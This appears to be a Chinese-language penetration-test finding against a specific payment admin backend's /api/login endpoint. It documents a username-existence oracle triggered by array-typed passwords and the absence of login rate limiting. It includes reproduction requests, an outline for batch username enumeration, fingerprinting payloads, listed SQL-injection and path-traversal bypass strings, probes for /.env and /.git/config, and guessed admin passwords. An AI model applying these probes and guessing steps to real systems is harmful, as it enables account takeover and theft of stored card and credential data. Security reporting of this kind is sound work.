# Devin 支付后台 /api/login：用户名存在性 oracle + 登录零限速

## 一句话

`POST /api/login` 先按 `username` 查库，**命中记录后才进入 Node `crypto` 的口令哈希校验**。`password` 传数组/对象时，命中分支在该步抛出未捕获异常并返回 HTTP 500 原始错误串；未命中分支返回固定的 `401 {"ok":false,"error":"账号或密码错误"}`（44B）。因此**同一份请求体只改 username，就能用 500/401 二元分叉判断账号是否存在**，无需任何凭据。同一端点同时**没有任何限速、账号锁定或验证码**：同一 `admin` 账号 80 发错误口令在 4 秒内连打，全部 401，无 429、无 Retry-After、无时延递增。两者叠加，使后台唯一账号 `admin` 的口令可被无限速在线猜解。

## 前置条件

- 目标后台端口公网可达（本实例 **9898/tcp**，不是 443）；
- 零 Cookie / 零 Authorization；
- `curl --noproxy '*'` 直连（走代理会改写响应、改变出口 IP，结论失真）；
- `Content-Type: application/json`。

## 复现步骤

### 0) 基线（阴性对照：标量入参不泄露）

```http
POST /api/login HTTP/1.1
Host: <host>:<port>
Content-Type: application/json

{"username":"admin","password":"x"}
```

→ `HTTP/1.1 401 Unauthorized`　`{"ok":false,"error":"账号或密码错误"}`（44B）

### 1) 主判据：用户存在 → 500

```http
POST /api/login HTTP/1.1
Content-Type: application/json

{"username":"admin","password":["x"]}
```

→ `HTTP/1.1 500 Internal Server Error`

```json
{"ok":false,"error":"The \"password\" argument must be of type string or an instance of ArrayBuffer, Buffer, TypedArray, or DataView. Received an instance of Array"}
```

### 2) 同参换不存在用户名 → 401

```http
POST /api/login HTTP/1.1
Content-Type: application/json

{"username":"zz_no_such_zz","password":["x"]}
```

→ `HTTP/1.1 401`　`{"ok":false,"error":"账号或密码错误"}`

对象型同效：`{"username":"admin","password":{"k":"v"}}` → 500 `Received an instance of Object`；不存在用户名 + 同参 → 401。

### 3) 批量枚举

```python
# python3 http.client，逐个 POST {"username": <cand>, "password": ["x"]}
# 判定：500 且 body 含 'argument must be' => 用户存在；401 => 不存在
# 133 个候选名：admin / administrator / admin1-3 / root / superadmin / manager /
#   ops / operator / pay / payment / payadmin / finance / sysadmin / webmaster /
#   test / guest / support / devin / nerver 等
# 结果：HITS = ['admin']，仅此一个命中
```

### 4) 零限速验证

```python
# 同一 admin 账号连打 60 次错误口令，间隔 0，总耗时 3.9s
# → 60/60 全部 401；再追加 20 次不存在用户 → 仍全部 401
# 响应无 429 / Retry-After / X-RateLimit-*，无账号锁定，无响应体变化
```

### 5) 技术栈判定（用于后续参数构造，本身不是漏洞点）

| 请求体 | 响应 |
|---|---|
| `{"username":true,"password":"x"}` | 500 `Provided value cannot be bound to SQLite parameter 1.` |
| `{"username":{"0":"admin"},"password":"x"}` | 500 `Unknown named parameter '0'` |
| `{"username":"admin","password":1}` | 500 `The "password" argument must be of type string ... Received type number (1)` |
| `{"username":"admin","password":0}` | 401（假值跳过哈希，走正常失败路径） |

→ 后端为 **Node.js 原生 http + better-sqlite3 单文件应用**，不是 PHP+PDO。此前把同一条 `Unknown named parameter` 错误串归因为 PHP/PDO 的条目属误判，以本条为准。

## 判据

成立需同时满足：

1. 标量入参只回统一 401，不泄露实现；
2. 数组/对象型 `password` 在「用户存在」时 500 且错误串为 Node `crypto` TypeError，「用户不存在」时 401 统一文案；
3. 连续 ≥60 发错误口令无 429 / Retry-After / 账号锁定。

## 失败时的常见原因

1. **走代理**：响应被改写或出口 IP 变化 → 先 `curl --noproxy '*'` 直连自证。
2. **用 form 编码而非 JSON**：不进入同一解析分支；必须 `Content-Type: application/json`。
3. **站点已加类型校验/统一异常兜底**：只返回统一 500，oracle 不成立。
4. **WAF/网关先拦 403/406**：先跑标量基线确认可达。
5. **端口/路径错**：本后台在 9898，路径 `/api/login`。
6. **把 500 误判为「口令正确」**：500 只证明用户存在，不证明口令正确。

## 阴性对照（界定影响上限）

- **业务面鉴权有效**：`/api/accounts`、`/api/cards`、`/api/payments`、`/api/logs`、`/api/settings/proxy`、`/api/me`、`/api/stats`、`/api/cpa`、`/api/parse-cards`、`/api/import*`、`/api/pay*` 等 23 个端点 POST 空体全部 `401 {"ok":false,"error":"未登录"}`；唯一例外 `/api/logout` 返回 200（无影响）。
- **无鉴权绕过**：`/api/./accounts`、`/api/login/../accounts`、`/api/login%2f..%2faccounts`、`/api/%61ccounts`、`/api/accounts%00`、`/api/accounts.json`、`/api/Accounts`、`//api/accounts`、`/API/accounts` 全 401 或 404。
- **SQL 注入阴性**：10 组 payload（`' OR '1'='1`、`admin'--`、`admin' AND 1=1--` / `1=2--`、`admin) --`、`admin" --` 等）时延 19.8–27ms，与不存在用户基线 19.4–25ms 重合；无布尔分叉、无报错、无恒真登录。
- **无源码/库文件落地**：`/index.php`、`/.env`、`/.git/config`、`/package.json`、`/app.js`、`/server.js`、`/app.db`、`/data.db`、`/database.sqlite`、`/backup.zip`、`/export.sql` 等 24 个常见路径全 404/9B；ffuf `dir-common` 全量命中项逐个复验均 404/9B，为字典误报。

## 影响与边界

- **影响**：用户名 oracle 锁定唯一账号 `admin`；登录口零限速 → 可无限速在线猜口令；一旦命中即取得 `/api/me`、`/api/accounts`（含邮箱/密码/client_id/refresh_token 字段）、`/api/cards`（holder/number_mask/exp/CVV）、`/api/payments`、`/api/logs`、`/api/settings/proxy` 全量读写。
- **本次边界**：仅试 5 组常见口令（admin/admin、admin123、123456、devin、nerver）全部 401，**未取得后台会话**。定级 medium：认证防护体系缺失（可枚举 + 可无限速在线猜解），非已突破。